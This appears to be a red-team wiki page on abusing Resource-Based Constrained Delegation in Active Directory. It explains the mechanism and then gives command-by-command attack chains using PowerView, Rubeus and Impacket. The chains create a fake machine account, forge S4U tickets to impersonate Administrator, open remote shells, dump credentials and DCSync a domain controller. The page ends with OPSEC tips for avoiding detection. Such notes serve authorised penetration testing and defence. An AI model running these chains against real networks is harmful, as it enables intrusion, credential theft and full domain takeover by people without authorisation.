# Resource-Based Constrained Delegation (RBCD)

> Parent page: [Delegation Attacks](delegation.md)

## 5. Resource-Based Constrained Delegation (RBCD)

### 5.1 How It Works

- Traditional delegation: the source says "I can delegate TO these targets".
- RBCD: the target says "These sources are allowed to delegate TO ME".
- Attribute on the target computer: `msDS-AllowedToActOnBehalfOfOtherIdentity`. It holds the SID of each account allowed to delegate to this computer.
- Any account with permission to modify `msDS-AllowedToActOnBehalfOfOtherIdentity` on the target computer object (e.g., `GenericWrite`, `GenericAll`, `WriteProperty` on that attribute, or `WriteDACL`/`WriteOwner` to grant it) can set RBCD. Domain Admin is not needed.

Common ways to get RBCD:

1. Permission to write `msDS-AllowedToActOnBehalfOfOtherIdentity` on the target computer object (e.g., `GenericWrite`, `GenericAll`, or `WriteProperty`)
2. `WriteProperty` on the target computer
3. `WriteDACL` on the target computer (change the ACL first)
4. Ownership of the target computer object
5. SYSTEM on any machine in the domain (write RBCD on itself)
6. Machine Account Quota (MAQ) above 0 (default is 10): create a computer account

RBCD requirements:

1. An account you control with an SPN. Machine accounts always have SPNs. Service accounts may have SPNs. With MAQ above 0, you can create a machine account.
2. Write access on the target computer's AD object.

```text
Attacker controls <FAKE_COMPUTER>$; has GenericWrite on <TARGET_COMPUTER>
  → Set <TARGET_COMPUTER>'s msDS-AllowedToActOnBehalfOfOtherIdentity to <FAKE_COMPUTER>$
  → S4U2Self: <FAKE_COMPUTER>$ requests a TGS for Administrator to <FAKE_COMPUTER>$
  → S4U2Proxy: <FAKE_COMPUTER>$ requests a TGS for Administrator to cifs/<TARGET_COMPUTER>
  → Present the TGS → SYSTEM on <TARGET_COMPUTER>
```

### 5.2 Enumeration

```powershell
# Find computers with the RBCD attribute set
Get-DomainComputer | Where-Object {$_.'msds-allowedtoactonbehalfofotheridentity' -ne $null} | \
  select name, 'msds-allowedtoactonbehalfofotheridentity'

# Find accounts with write access on a computer object
Get-DomainObjectAcl -Identity <TARGET_COMPUTER> -ResolveGUIDs | \
  Where-Object {$_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll|WriteDacl"} | \
  select SecurityIdentifier, ActiveDirectoryRights

# Translate a SID to a name
Convert-SidToName <SID>

# Check if your current user has write access on any computer
$currentSID = (Get-DomainUser $env:USERNAME).objectsid
Get-DomainObjectAcl -LDAPFilter "(objectClass=computer)" -ResolveGUIDs | \
  Where-Object {$_.SecurityIdentifier -eq $currentSID -and
                $_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll"}

# Check Machine Account Quota (MAQ)
Get-DomainObject -Identity "DC=<DOMAIN>,DC=<TLD>" -Properties ms-DS-MachineAccountQuota
```

```bash
# LDAP from Linux: computers with RBCD set
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' \
  '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)' \
  sAMAccountName msDS-AllowedToActOnBehalfOfOtherIdentity

# Check MAQ
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'DC=<DOMAIN>,DC=<TLD>' '(objectClass=domain)' ms-DS-MachineAccountQuota
```

> If MAQ is above 0, any domain user can create machine accounts, so RBCD is possible. BloodHound is the best tool for finding paths. Look for `GenericWrite`, `GenericAll`, and `WriteDacl` edges to computer objects.

### 5.3 Exploitation — Windows (PowerView + Rubeus)

```powershell
# Step 1: create a fake machine account
. .\Powermad.ps1
New-MachineAccount -MachineAccount '<FAKE_COMPUTER>$' `
  -Password $(ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force)
Get-DomainComputer '<FAKE_COMPUTER>$' | select name, objectsid
$FakeSID = (Get-DomainComputer '<FAKE_COMPUTER>$').objectsid

# Step 2: set RBCD on the target computer (needs GenericWrite)
$SD = New-Object Security.AccessControl.RawSecurityDescriptor `
  -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$FakeSID)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)

Get-DomainComputer <TARGET_COMPUTER> | Set-DomainObject `
  -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
Get-DomainComputer <TARGET_COMPUTER> | select 'msds-allowedtoactonbehalfofotheridentity'

# Step 3: get a TGT for the fake machine account
.\Rubeus.exe asktgt /user:'<FAKE_COMPUTER>$' /password:'<PASSWORD>' `
  /domain:<DOMAIN> /dc:<DC_IP> /nowrap

# Step 4: S4U2Self + S4U2Proxy — impersonate Administrator on the target
.\Rubeus.exe s4u /ticket:<FAKE_TGT_BASE64> `
  /impersonateuser:Administrator `
  /msdsspn:cifs/<TARGET_FQDN> `
  /ptt

# Step 5: access the target
klist
dir \\<TARGET_COMPUTER>\C$
```

```cmd
.\PsExec.exe \\<TARGET_COMPUTER> cmd.exe
```

### 5.3 Exploitation — Linux (Impacket)

```bash
# Step 1: create a fake machine account
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Step 2: set the RBCD attribute on the target
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -dc-ip <DC_IP> \
  -action write '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Verify
impacket-rbcd -t <TARGET_COMPUTER> -dc-ip <DC_IP> \
  -action read '<DOMAIN>/<USERNAME>:<PASSWORD>'
```

```bash
# Step 3: get a TGT for the fake machine account
impacket-getTGT -dc-ip <DC_IP> '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'
export KRB5CCNAME=./'<FAKE_COMPUTER>$'.ccache

# Step 4: S4U full chain — ticket for Administrator on the target
impacket-getST -spn 'cifs/<TARGET_FQDN>' \
  -impersonate 'Administrator' \
  -dc-ip <DC_IP> \
  '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'
export KRB5CCNAME=./Administrator.ccache

# Step 5: remote access as Administrator
impacket-psexec -k -no-pass <TARGET_FQDN>
impacket-wmiexec -k -no-pass <TARGET_FQDN>
impacket-smbclient -k -no-pass <TARGET_FQDN>
impacket-secretsdump -k -no-pass <TARGET_FQDN>
```

### RBCD on a Domain Controller (Full Domain Compromise)

If you have `GenericWrite` on the DC computer object, set RBCD and delegate to the DC. Then impersonate a Domain Admin and DCSync.

```bash
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <DC_HOST> -dc-ip <DC_IP> \
  -action write '<DOMAIN>/<USERNAME>:<PASSWORD>'

impacket-getST -spn 'cifs/<DC_FQDN>' \
  -impersonate 'Administrator' \
  -dc-ip <DC_IP> \
  '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'

export KRB5CCNAME=./Administrator.ccache
impacket-secretsdump -k -no-pass <DC_FQDN>
```

### Cleanup

```bash
# Remove the RBCD attribute
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -dc-ip <DC_IP> \
  -action remove '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Delete the fake machine account
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' \
  -dc-ip <DC_IP> -action delete '<DOMAIN>/<USERNAME>:<PASSWORD>'
```

```powershell
# Windows cleanup
Set-DomainObject -Identity <TARGET_COMPUTER> `
  -Clear 'msds-allowedtoactonbehalfofotheridentity'
```

---

## 6. Machine Account Quota (MAQ) + RBCD Chain

By default, `ms-DS-MachineAccountQuota = 10`. Any domain user can create up to 10 computer accounts. Computer accounts always have SPNs. Create a fake computer account and use it for RBCD.

Requirements: a domain user, `GenericWrite` on any computer, MAQ above 0.

```powershell
# Check MAQ
(Get-DomainObject -Identity "DC=<DOMAIN>,DC=<TLD>").'ms-DS-MachineAccountQuota'

# Count how many machines the current user already created
Get-DomainComputer -LDAPFilter "(ms-DS-CreatorSID=<USER_SID>)"
```

```bash
# One-command automated chain from Linux
# Step 1: create a machine account
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Step 2: set RBCD
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -action write \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# Step 3: get a service ticket (S4U chain)
impacket-getST -spn 'cifs/<TARGET_FQDN>' \
  -impersonate 'Administrator' \
  -dc-ip <DC_IP> '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'

# Step 4: use the ticket
export KRB5CCNAME=./Administrator.ccache
impacket-psexec -k -no-pass <TARGET_FQDN>
```

OPSEC:

- Creating a machine account logs Security event `4741`.
- Use a realistic machine account name.
- Use a random password.
- Clean up the machine account soon after the attack.
- Alternatively, use an existing compromised machine account. It creates less noise.

---

